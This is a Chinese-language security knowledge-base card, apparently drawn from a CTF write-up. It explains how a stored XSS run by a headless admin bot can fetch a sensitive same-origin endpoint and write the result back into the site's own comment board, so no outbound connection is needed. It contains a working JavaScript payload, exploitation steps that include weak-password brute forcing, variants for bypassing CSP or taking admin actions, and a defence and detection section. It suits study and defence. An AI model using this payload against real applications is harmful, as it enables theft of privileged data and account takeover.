---
id: web-generic-xss-headless-admin-bot-inapp-comment-echo-exfil
title: 无头管理员机器人触发的存储型 XSS：无出网条件下把敏感接口结果 POST 回站内评论框，再从前台读回
type: scenario
domain: web
path: web/generic/xss
technique: stored-xss-admin-bot-inapp-writeback-exfil
tags:
- xss
- stored-xss
- headless-browser
- admin-bot
- exfiltration
- same-origin
- web
- no-egress
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1087
  verified_at: '2026-12-12T19:12:03+08:00'
  notes: 已对照原文全文与4张图核对；留言板无编码拼接评论、chromedp自动登录admin、/flag仅凭session、fetch同源取数后POST回评论站内回显与图2回显一致；弱口令888888与图1一致；卡内已规避比赛名，用形如XXXX{...}表述；无泄漏字段；与既有SSTI竞态卡、其他XSS卡均为related不同链
url: /docs/web/generic/xss/web-generic-xss-headless-admin-bot-inapp-comment-echo-exfil/
draft: false
kb_aliases:
- 不出网 XSS 回显
- 站内回显代替外带
- 存储型 XSS 打无头浏览器
- 管理员机器人 XSS
- 评论框回写外带
- fetch flag 回写评论
- 同源回显 XSS
---

## 一句话结论

当存储型 XSS 在管理员（或无头浏览器机器人）会话中执行、而攻击者拿不到出站回连通道（目标不出网或只允许站内流量）时，可以让 XSS 以管理员同源身份 `fetch` 敏感接口（如 `/flag`），再把结果通过应用自己的写接口（如留言板 POST 评论）写回站内存储，攻击者随后用普通账号刷新页面即可读回——用“站内写-读闭环”代替外部监听器完成数据外带。

## 原理

- **触发面**：留言板类应用把用户评论直接拼进 HTML 返回（`htmlContent += "<li>" + comment + "</li>"`，无 HTML 编码），构成存储型 XSS；普通用户可发评论，管理员/机器人会访问同一页面。
- **机器人行为**：管理员页面被访问时，服务端用无头浏览器（案例为 Go chromedp）以 `admin` 身份自动登录并导航到主页，浏览器上下文里携带管理员会话 Cookie，XSS 因此在管理员权限下执行。
- **同源取数**：payload 里 `fetch("/flag")` 走同源请求，浏览器自动带上管理员的会话 Cookie；`/flag` 只检查 session 中 `username == "admin"`，于是返回敏感数据（原文为 flag）。`HttpOnly` 对 `fetch` 无效——脚本不需要读 Cookie，只需要让浏览器替它发请求。
- **站内回写**：payload 把返回值用 `encodeURIComponent` 后 POST 到 `/`（表单 `comment=...`），应用把内容追加进评论列表并持久化。攻击者刷新留言板即可看到管理员 XSS 写回的评论，从而读回数据。整条外带通道完全由目标应用自身构成，不依赖攻击者服务器、DNS 或任何出站连接。
- **为什么可行**：同源策略允许 XSS 向本域任意接口发请求；应用的“写评论”接口只校验登录会话（管理员已具备），且写回的内容对所有人可见——取数接口、写回接口、读取入口三者都落在同一个应用里。
- **与常规 blind XSS 的差异**：常规做法是 `new Image().src = "http://attacker/?c="+data` 或 webhook，需要目标出网；本手法把“外带”降级为“站内状态变更”，适用于网络隔离/无外网的目标。

## 触发条件

- 应用存在存储型 XSS（如评论、昵称、留言等字段原样输出），且管理员/机器人会浏览该页面。
- 机器人使用真实管理员会话运行（本例服务端自动登录 admin 后访问首页），XSS 在管理员浏览器上下文执行。
- 存在同源敏感接口（返回敏感数据且仅凭会话鉴权），以及一个“写入后攻击者可读回”的站内存储点（评论、个人资料、备注、收藏等）。
- 攻击者拥有可正常登录的普通账号，用于投递 XSS 和读取回写结果。
- 目标不需要出网；但攻击者需能再次访问站内读取结果。

## 利用步骤

1. 以普通用户登录（案例入口为弱口令：Burp Intruder 跑常见口令，命中 `shallot/888888`），确认评论区存在存储型 XSS。
2. 提交评论，内容为在管理员上下文执行的 JS：同源请求敏感接口，再把结果 POST 回评论接口。
3. 触发机器人：访问会拉起无头浏览器的页面（本例 `GET /admin` 会用 chromedp 自动登录 admin 并访问首页）。
4. 机器人加载首页时评论中的 script 执行：`fetch('/flag')` 拿到敏感数据，随即 `fetch('/', {method:'POST', body:'comment='+encodeURIComponent(flag)})` 写回评论。
5. 攻击者刷新留言板，在评论列表里读到管理员写回的数据（案例评论中出现完整 flag）。
6. 若一次性拿不到，可在 payload 中先探测接口路径/调整编码，再次触发机器人。

## PoC

```javascript
<script>
fetch("/flag")
  .then(response => response.text())
  .then(flag => {
    fetch("http://127.0.0.1:8888/", {          // 相对路径或本站地址均可，不依赖外网
      method: "POST",
      headers: {"Content-Type": "application/x-www-form-urlencoded"},
      body: "comment=" + encodeURIComponent(flag)
    });
  })
  .catch(error => console.log("Error:", error));
</script>
```

触发：访问 `/admin` 拉起管理员机器人；随后刷新首页评论列表，可见回写内容（案例为形如 `XXXX{...}` 的 flag）。

## 变体与关联

- **回写点变体**：评论换成昵称、个人简介、工单、头像文件名、收藏夹等“写入后攻击者可读”的存储点；也可写到只有普通用户自己能看的位置以减少暴露。
- **请求方式变体**：若 CSP `connect-src` 限制 fetch/XHR，可改用表单自动提交（`form.action` + `submit()`，受 `form-action` 约束）或 `location` 跳转到带数据的 URL；若无 CSP，任何同源写接口都可用。
- **取数变体**：敏感接口不一定是 GET；可先同源读取 CSRF token 再 POST；也可直接以管理员身份执行敏感操作（改密、加管理员）而不回显数据。
- **关联**：`[[web-generic-xss-admin-blind-stored-registration]]`（后台盲打存储型 XSS）提供投递面；`[[web-generic-xss-data-exfiltration-jsonp-image-beacon-multi-channel]]` 是常规出网外带，本卡是其“无出网”替代方案；`[[web-generic-xss-csp-self-callback-perload-char-limit-staging]]` 利用站内可控资源暂存数据，思路相近。
- **边界**：机器人不携带真实会话、应用对评论做 HTML 编码、或写回内容不向攻击者可见时，链断。

## 检测与防御

- **防御**：对用户输入做上下文相关 HTML 编码（根因）；机器人使用隔离的浏览器配置与专用低权限账号，不沿用真实管理员会话；限制机器人可访问的接口范围；评论等写接口校验来源与频次；对敏感接口增加二次确认而非仅凭会话。
- **检测**：评论内容出现 `fetch(`、`XMLHttpRequest`、`<script>`、`onerror`、`encodeURIComponent` 等特征；管理员账号在异常时间/无交互情况下访问敏感接口并紧接着调用写接口；评论中出现疑似密钥/flag 格式内容；同一 IP 短时间内“发评论 → 访问管理页面 → 刷新评论”的行为序列。
